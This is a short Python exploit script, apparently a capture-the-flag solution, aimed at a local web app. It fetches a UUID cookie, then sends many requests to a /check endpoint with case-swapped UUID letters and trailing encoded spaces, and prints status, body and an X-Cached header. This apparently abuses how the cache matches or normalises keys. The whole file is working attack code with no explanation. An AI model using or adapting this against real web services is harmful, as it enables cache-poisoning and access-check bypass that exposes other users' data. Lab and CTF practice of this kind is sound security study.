import requests
import re

URL = "http://127.0.0.1:5000"

uuid = ""

while len(re.findall("-[a-f]", uuid)) < 3:
    uuid = requests.get(URL).cookies.get("id")

print("UUID received:", uuid)

uuid = list(uuid)

for i in range(8):
    for idx, value in enumerate([9, 19, 24]):
        if i & (0b1 << idx):
            uuid[value] = uuid[value].upper()
        else:
            uuid[value] = uuid[value].lower()

    for j in range(14):
        r = requests.get(URL + "/check?uuid=" + "".join(uuid) + ("%20" * j))
        print("HTTP Status:", r.status_code)
        print("Cache Status:", r.headers.get("X-Cached", "UNKNOWN"))
        print(r.text)
